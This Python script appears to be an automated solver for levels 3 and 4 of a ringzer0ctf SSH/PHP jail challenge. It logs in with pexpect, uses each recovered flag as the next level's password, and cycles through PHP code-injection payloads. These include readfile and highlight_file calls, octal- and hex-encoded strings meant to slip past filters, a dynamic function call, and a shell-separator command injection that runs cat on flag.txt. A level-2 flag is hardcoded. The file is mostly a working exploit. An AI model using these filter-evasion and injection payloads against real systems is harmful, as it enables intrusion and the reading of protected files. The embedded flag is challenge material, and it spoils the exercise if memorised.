#!/usr/bin/env python3
import os
import re
import sys
import time

import pexpect

HOST = "challenges.ringzer0ctf.com"
FLAG_RE = re.compile(r"FLAG-[A-Za-z0-9]+")


def octal_string(s):
    # The SSH wrapper passes input through one shell-like layer before PHP argv.
    # Double the backslash so PHP receives a real octal escape.
    return '"' + "".join(f"\\\\{ord(c):03o}" for c in s) + '"'


def hex_string(s):
    return '"' + "".join(f"\\x{ord(c):02x}" for c in s) + '"'


def session(user, port, password, payloads, timeout=12):
    print(f"\n### connecting {user}:{port}")
    child = pexpect.spawn(
        "ssh",
        [
            "-tt",
            "-o",
            "StrictHostKeyChecking=no",
            "-o",
            "UserKnownHostsFile=/dev/null",
            "-o",
            "PreferredAuthentications=password",
            "-o",
            "PubkeyAuthentication=no",
            "-p",
            str(port),
            f"{user}@{HOST}",
        ],
        encoding="utf-8",
        timeout=timeout,
    )
    transcript = ""
    try:
        idx = child.expect([r"[Pp]assword:", r"FLAG-[A-Za-z0-9]+", pexpect.EOF, pexpect.TIMEOUT])
        transcript += child.before + child.after
        if idx == 0:
            child.sendline(password)
        elif idx == 1:
            print(transcript)
            child.close(force=True)
            return FLAG_RE.findall(transcript)[-1], transcript
        else:
            print(transcript)
            child.close(force=True)
            return None, transcript

        child.expect([r".+", pexpect.TIMEOUT, pexpect.EOF], timeout=timeout)
        transcript += child.before + child.after
        print(transcript)

        for name, payload in payloads:
            print(f"\n--- {user} payload {name}: {payload}")
            child.sendline(payload)
            time.sleep(0.8)
            try:
                child.expect([r"FLAG-[A-Za-z0-9]+", r"\n", pexpect.TIMEOUT, pexpect.EOF], timeout=timeout)
            except Exception:
                pass
            # Drain currently available output without waiting for a prompt shape.
            while True:
                try:
                    chunk = child.read_nonblocking(size=4096, timeout=0.2)
                    transcript += chunk
                    print(chunk, end="")
                except Exception:
                    break
            flags = FLAG_RE.findall(transcript)
            if flags:
                child.close(force=True)
                return flags[-1], transcript
        child.close(force=True)
        return None, transcript
    except Exception as exc:
        transcript += f"\nEXCEPTION:{exc!r}\n"
        print(transcript)
        child.close(force=True)
        return None, transcript


def main():
    nonce = os.environ.get("VERIFY_NONCE", f"interactive-{int(time.time())}")
    print(f"NONCE:{nonce}")
    level2_flag = "FLAG-YlxV8cCg84zvUtt595dla5un9EW57BCL"

    level3_payloads = [
        ("source-empty", ""),
        ("readfile-relative", "readfile('flag.txt');"),
        ("readfile-absolute", "readfile('/home/level3/flag.txt');"),
        (
            "highlight-file-octal",
            "highlight_file(" + octal_string("/home/level3/flag.txt") + ");",
        ),
        (
            "highlight-file-hex",
            "highlight_file(" + hex_string("/home/level3/flag.txt") + ");",
        ),
        (
            "show-source-octal",
            "show_source(" + octal_string("/home/level3/flag.txt") + ");",
        ),
        (
            "octal-readfile-absolute",
            '$f=' + octal_string("readfile") + ';$f(' + octal_string("/home/level3/flag.txt") + ");",
        ),
        ("print-getcwd", "print(getcwd());"),
        ("dir", 'print_r(scandir("."));'),
    ]
    level3_flag, _ = session("level3", 10225, level2_flag, level3_payloads)
    if not level3_flag:
        print("NO_LEVEL3_FLAG")
        return 2
    print(f"\nLEVEL3_FLAG:{level3_flag}")

    level4_payloads = [
        ("source-empty", ""),
        ("shell-separator-id", ";id;"),
        ("shell-separator-cat-flag", ";/bin/cat /home/level4/flag.txt;"),
        ("highlight-file-self", "highlight_file(__FILE__);"),
        ("highlight-dir", "highlight_file(__DIR__);"),
        ("print-dir", "print(__DIR__);"),
        ("phpinfo", "phpinfo();"),
        ("ini-loaded-file", "print(php_ini_loaded_file());"),
        ("glob-dir", "print_r(glob(__DIR__));"),
        ("glob-file", "print_r(glob(__FILE__));"),
        ("glob-dir-first-highlight", "highlight_file(glob(__DIR__)[0]);"),
        ("glob-file-first-highlight", "highlight_file(glob(__FILE__)[0]);"),
        ("readfile-relative", "readfile('flag.txt');"),
        ("readfile-absolute", "readfile('/home/level4/flag.txt');"),
        (
            "highlight-file-octal",
            "highlight_file(" + octal_string("/home/level4/flag.txt") + ");",
        ),
        (
            "highlight-file-hex",
            "highlight_file(" + hex_string("/home/level4/flag.txt") + ");",
        ),
        (
            "show-source-octal",
            "show_source(" + octal_string("/home/level4/flag.txt") + ");",
        ),
        (
            "octal-readfile-absolute",
            '$f=' + octal_string("readfile") + ';$f(' + octal_string("/home/level4/flag.txt") + ");",
        ),
        ("print-getcwd", "print(getcwd());"),
        ("dir", 'print_r(scandir("."));'),
    ]
    level4_flag, _ = session("level4", 10226, level3_flag, level4_payloads)
    if not level4_flag:
        print("NO_LEVEL4_FLAG")
        return 3
    print(f"\nFLAG:{level4_flag}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
